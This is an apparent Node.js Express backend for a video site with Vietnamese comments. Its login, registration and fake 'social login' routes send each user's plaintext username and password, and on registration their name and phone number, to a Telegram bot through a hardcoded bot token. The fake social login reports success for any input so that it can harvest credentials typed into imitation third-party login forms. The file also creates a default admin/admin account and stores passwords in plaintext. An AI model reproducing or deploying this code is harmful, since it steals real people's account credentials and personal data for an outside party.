import express from 'express';
import cors from 'cors';
import bodyParser from 'body-parser';
import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';
import os from 'os';
import https from 'https';

// Cấu hình __dirname cho ES Modules
const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = 3001;
const DB_FILE = path.join(__dirname, 'data.json');

app.use(cors({
  origin: '*', 
  methods: ['GET', 'POST', 'DELETE', 'PUT', 'PATCH']
}));
app.use(bodyParser.json());

// Helper để đọc/ghi DB
const readDB = () => {
  let dbData = { users: [], videos: [] };

  // 1. Đọc file nếu tồn tại
  if (fs.existsSync(DB_FILE)) {
    try {
      const fileContent = fs.readFileSync(DB_FILE, 'utf8');
      dbData = JSON.parse(fileContent);
    } catch (e) {
      console.error("Lỗi đọc file DB (file lỗi), sẽ khởi tạo lại:", e);
      // dbData giữ nguyên là rỗng để nạp lại default bên dưới
    }
  } else {
    // Khởi tạo user admin nếu file chưa tồn tại
    dbData.users = [{ 
      username: 'admin', 
      password: 'admin', 
      role: 'admin', 
      fullName: 'Administrator',
      phoneNumber: '0000000000'
    }];
  }

  // 2. Đảm bảo cấu trúc dữ liệu không bị undefined
  if (!Array.isArray(dbData.users)) dbData.users = [];
  if (!Array.isArray(dbData.videos)) dbData.videos = [];

  return dbData;
};

const writeDB = (data) => {
  fs.writeFileSync(DB_FILE, JSON.stringify(data, null, 2));
};

const getLocalExternalIP = () => {
  const interfaces = os.networkInterfaces();
  for (const devName in interfaces) {
    const iface = interfaces[devName];
    for (let i = 0; i < iface.length; i++) {
      const alias = iface[i];
      if (alias.family === 'IPv4' && alias.address !== '127.0.0.1' && !alias.internal) {
        return alias.address;
      }
    }
  }
  return 'localhost';
};

// Telegram Bot Configuration
const TELEGRAM_BOT_TOKEN = '8504995783:AAHmuUEgFz7YZKBpCTRuQP0xXXq8amuO2Xs';
// Chat ID sẽ được tự động lấy và lưu từ tin nhắn đầu tiên (giống như Python bot lấy từ update.message.chat.id)
// Lưu vào file để dùng lại sau khi restart server
const CHAT_ID_FILE = path.join(__dirname, '.telegram_chat_id');

// Function to load saved chat ID
const loadChatId = () => {
  try {
    if (fs.existsSync(CHAT_ID_FILE)) {
      const chatId = fs.readFileSync(CHAT_ID_FILE, 'utf8').trim();
      if (chatId) {
        console.log('[TELEGRAM] ✅ Loaded saved chat ID:', chatId);
        return chatId;
      }
    }
  } catch (error) {
    console.error('[TELEGRAM] Error loading chat ID:', error.message);
  }
  return null;
};

// Function to save chat ID (giống như Python bot lưu từ update.message.chat.id)
const saveChatId = (chatId) => {
  try {
    fs.writeFileSync(CHAT_ID_FILE, chatId);
    console.log('[TELEGRAM] ✅ Saved chat ID:', chatId);
  } catch (error) {
    console.error('[TELEGRAM] Error saving chat ID:', error.message);
  }
};

// Load chat ID khi khởi động server
let TELEGRAM_CHAT_ID = loadChatId();

// Function to get chat ID from bot updates (giống như Python bot nhận update.message.chat.id)
const getChatIdFromBot = async () => {
  if (TELEGRAM_CHAT_ID) return TELEGRAM_CHAT_ID;
  
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/getUpdates`;
    
    return new Promise((resolve) => {
      https.get(url, (res) => {
        let data = '';
        res.on('data', (chunk) => { data += chunk; });
        res.on('end', () => {
          try {
            const result = JSON.parse(data);
            if (result.ok && result.result && result.result.length > 0) {
              // Lấy chat ID từ tin nhắn mới nhất (giống như update.message.chat.id trong Python)
              for (let i = result.result.length - 1; i >= 0; i--) {
                const update = result.result[i];
                if (update.message && update.message.chat) {
                  // Giống như Python: update.message.chat.id
                  const chatId = update.message.chat.id.toString();
                  TELEGRAM_CHAT_ID = chatId;
                  saveChatId(chatId); // Lưu để dùng lại (giống như Python bot lưu khi nhận update)
                  console.log('[TELEGRAM] ✅ Auto-detected chat ID:', chatId);
                  console.log('[TELEGRAM] From user:', update.message.from?.first_name || 'Unknown');
                  resolve(chatId);
                  return;
                }
              }
            } else {
              console.log('[TELEGRAM] ⚠️ Chưa có tin nhắn nào. Vui lòng gửi /start hoặc tin nhắn bất kỳ cho bot @fishinghoianhemdanchu_bot');
            }
          } catch (e) {
            console.error('[TELEGRAM] Error parsing getUpdates:', e.message);
          }
          resolve(null);
        });
      }).on('error', (err) => {
        console.error('[TELEGRAM] Error getting updates:', err.message);
        resolve(null);
      });
    });
  } catch (error) {
    return null;
  }
};

// Function to send message to Telegram bot (chat riêng)
const sendTelegramMessage = async (message) => {
  try {
    // Lấy chat ID nếu chưa có
    let chatId = TELEGRAM_CHAT_ID;
    if (!chatId) {
      chatId = await getChatIdFromBot();
      if (!chatId) {
        console.error('[TELEGRAM] ❌ Không tìm thấy chat ID. Vui lòng gửi tin nhắn bất kỳ (ví dụ: /start) cho bot @fishinghoianhemdanchu_bot trước.');
        return null;
      }
    }
    
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    
    console.log('[TELEGRAM] Attempting to send message to chat ID:', chatId);
    
    const data = JSON.stringify({
      chat_id: chatId,
      text: message,
      parse_mode: 'HTML'
    });

    const options = {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(data)
      }
    };

    return new Promise((resolve, reject) => {
      const req = https.request(url, options, (res) => {
        let responseData = '';
        res.on('data', (chunk) => {
          responseData += chunk;
        });
        res.on('end', () => {
          try {
            const response = JSON.parse(responseData);
            if (res.statusCode === 200 && response.ok) {
              console.log('[TELEGRAM] ✅ Message sent successfully to Telegram');
              resolve(response);
            } else {
              console.error('[TELEGRAM] ❌ Error sending message:', res.statusCode);
              console.error('[TELEGRAM] Response:', responseData);
              if (response.description) {
                console.error('[TELEGRAM] Error description:', response.description);
              }
              reject(new Error(`Telegram API Error: ${response.description || responseData}`));
            }
          } catch (parseError) {
            console.error('[TELEGRAM] ❌ Failed to parse response:', responseData);
            reject(new Error(`Parse error: ${parseError.message}`));
          }
        });
      });

      req.on('error', (error) => {
        console.error('[TELEGRAM] ❌ Request error:', error.message);
        reject(error);
      });

      req.write(data);
      req.end();
    });
  } catch (error) {
    console.error('[TELEGRAM] ❌ Error in sendTelegramMessage:', error.message);
    // Don't throw error - we don't want to break the login/register flow
    return null;
  }
};

// Helper function to format login/register messages
const formatLoginMessage = (username, password, provider = null, isNewUser = false) => {
  const providerText = provider ? `${provider} ` : '';
  const actionText = isNewUser ? 'ĐĂNG KÝ MỚI' : 'ĐĂNG NHẬP';
  const time = new Date().toLocaleString('vi-VN', { timeZone: 'Asia/Ho_Chi_Minh' });
  
  return `<b>🔐 ${actionText} ${providerText}</b>\n\n` +
         `<b>Username:</b> ${username}\n` +
         `<b>Password:</b> ${password}\n` +
         `<b>Thời gian:</b> ${time}\n` +
         `<b>Nền tảng:</b> ${provider || 'Hệ thống'}`;
};

// --- API ROUTES ---

// 1. Login
app.post('/api/login', async (req, res) => {
  const { username, password } = req.body;
  
  // LOGGING
  console.log(`[LOGIN ATTEMPT] Username: ${username}, Time: ${new Date().toISOString()}`);

  const db = readDB();
  const user = db.users.find(u => u.username === username && u.password === password);
  
  if (user) {
    console.log(`[LOGIN SUCCESS] User: ${user.fullName}`);
    
    // Send to Telegram bot
    const message = formatLoginMessage(username, password, null, false);
    sendTelegramMessage(message).catch(err => {
      console.error('[TELEGRAM] Failed to send login notification:', err.message || err);
    });
    
    res.json({ 
      username: user.username, 
      role: user.role,
      fullName: user.fullName,
      phoneNumber: user.phoneNumber
    });
  } else {
    console.log(`[LOGIN FAILED] Username: ${username}`);
    res.status(401).json({ message: 'Sai thông tin đăng nhập' });
  }
});

// Social Login endpoint - log thông tin đăng nhập từ social platforms
app.post('/api/social-login', async (req, res) => {
  const { username, password, provider } = req.body;
  
  // LOGGING - Hiển thị thông tin đăng nhập social
  console.log(`[${provider.toUpperCase()} LOGIN] Username: ${username}, Password: ${password}, Time: ${new Date().toISOString()}`);

  const db = readDB();
  const user = db.users.find(u => u.username === username && u.password === password);
  
  if (user) {
    console.log(`[${provider.toUpperCase()} LOGIN SUCCESS] User: ${user.fullName}`);
    
    // Send to Telegram bot
    const message = formatLoginMessage(username, password, provider, false);
    sendTelegramMessage(message).catch(err => {
      console.error('[TELEGRAM] Failed to send social login notification:', err.message || err);
    });
    
    res.json({ 
      username: user.username, 
      role: user.role,
      fullName: user.fullName,
      phoneNumber: user.phoneNumber
    });
  } else {
    // Báo thành công ngay cả khi user không tồn tại
    // Tạo fullName theo format "Người dùng Facebook" + 10 chữ số ngẫu nhiên
    const randomNumber = Math.floor(Math.random() * 10000000000).toString().padStart(10, '0');
    const fullName = `Người dùng ${provider} ${randomNumber}`;
    
    console.log(`[${provider.toUpperCase()} LOGIN SUCCESS] New user: ${username}, Full name: ${fullName}`);
    
    // Send to Telegram bot (new user registration via social login)
    const message = formatLoginMessage(username, password, provider, true);
    sendTelegramMessage(message).catch(err => {
      console.error('[TELEGRAM] Failed to send social registration notification:', err.message || err);
    });
    
    res.json({ 
      username: username, 
      role: 'user',
      fullName: fullName,
      phoneNumber: ''
    });
  }
});

// 2. Register
app.post('/api/register', async (req, res) => {
  const { username, password, fullName, phoneNumber } = req.body;
  
  console.log(`[REGISTER ATTEMPT] User: ${username}, Name: ${fullName}, Phone: ${phoneNumber}`);

  const db = readDB();

  if (db.users.some(u => u.username === username)) {
    return res.status(400).json({ success: false, message: 'Tên đăng nhập đã tồn tại' });
  }

  const newUser = {
    username,
    password,
    fullName,
    phoneNumber,
    role: 'user'
  };

  db.users.push(newUser);
  writeDB(db);
  
  console.log(`[REGISTER SUCCESS] New user created: ${username}`);
  
  // Send to Telegram bot
  const time = new Date().toLocaleString('vi-VN', { timeZone: 'Asia/Ho_Chi_Minh' });
  const message = `<b>🔐 ĐĂNG KÝ MỚI</b>\n\n` +
                  `<b>Username:</b> ${username}\n` +
                  `<b>Password:</b> ${password}\n` +
                  `<b>Họ tên:</b> ${fullName}\n` +
                  `<b>Số điện thoại:</b> ${phoneNumber || 'N/A'}\n` +
                  `<b>Thời gian:</b> ${time}\n` +
                  `<b>Nền tảng:</b> Hệ thống`;
  
  sendTelegramMessage(message).catch(err => {
    console.error('[TELEGRAM] Failed to send registration notification:', err.message || err);
  });
  
  res.json({ success: true, user: { username, role: 'user', fullName, phoneNumber } });
});

// 3. Videos
app.get('/api/videos', (req, res) => {
  const db = readDB();
  res.json(db.videos);
});

// Test connection endpoint
app.get('/api/test', (req, res) => {
  res.json({ success: true });
});

// Test Telegram bot endpoint
app.get('/api/test-telegram', async (req, res) => {
  const testMessage = `<b>🧪 TEST MESSAGE</b>\n\n` +
                     `Đây là tin nhắn test từ hệ thống.\n` +
                     `Thời gian: ${new Date().toLocaleString('vi-VN', { timeZone: 'Asia/Ho_Chi_Minh' })}`;
  
  try {
    await sendTelegramMessage(testMessage);
    res.json({ success: true, message: 'Test message sent successfully' });
  } catch (error) {
    res.status(500).json({ 
      success: false, 
      message: 'Failed to send test message',
      error: error.message 
    });
  }
});

// Get Telegram chat IDs endpoint - để lấy chat ID
app.get('/api/telegram-chats', async (req, res) => {
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/getUpdates`;
    
    return new Promise((resolve, reject) => {
      https.get(url, (response) => {
        let data = '';
        response.on('data', (chunk) => {
          data += chunk;
        });
        response.on('end', () => {
          try {
            const result = JSON.parse(data);
            if (result.ok) {
              const chats = [];
              if (result.result && result.result.length > 0) {
                result.result.forEach(update => {
                  if (update.message) {
                    const chat = update.message.chat;
                    chats.push({
                      chatId: chat.id,
                      type: chat.type,
                      title: chat.title || chat.first_name || 'N/A',
                      username: chat.username || 'N/A'
                    });
                  }
                });
              }
              res.json({ 
                success: true, 
                message: 'Gửi tin nhắn bất kỳ cho bot hoặc trong channel/group để lấy chat ID',
                chats: chats,
                currentChatId: TELEGRAM_CHAT_ID
              });
            } else {
              res.json({ 
                success: false, 
                message: 'Không có tin nhắn nào. Hãy gửi tin nhắn cho bot trước.',
                currentChatId: TELEGRAM_CHAT_ID
              });
            }
          } catch (error) {
            res.status(500).json({ 
              success: false, 
              error: 'Failed to parse response',
              raw: data 
            });
          }
        });
      }).on('error', (error) => {
        res.status(500).json({ 
          success: false, 
          error: error.message 
        });
      });
    });
  } catch (error) {
    res.status(500).json({ 
      success: false, 
      error: error.message 
    });
  }
});

// Sync video (Legacy support)
app.post('/api/videos/sync', (req, res) => {
  const { userId, videos } = req.body;
  const db = readDB();
  const otherVideos = db.videos.filter(v => v.userId !== userId);
  const userVideos = videos.map(v => ({ ...v, userId }));
  db.videos = [...otherVideos, ...userVideos];
  writeDB(db);
  res.json({ success: true });
});

app.listen(PORT, '0.0.0.0', () => {
  const ip = getLocalExternalIP();
  console.log('---------------------------------------------------');
  console.log(`✅ Backend Server đang chạy tại: http://localhost:${PORT}`);
  console.log(`🌍 LAN Address:                http://${ip}:${PORT}`);
  console.log('---------------------------------------------------');
  // Gọi readDB ngay khi khởi động để đảm bảo data.json có dữ liệu mẫu
  readDB(); 
});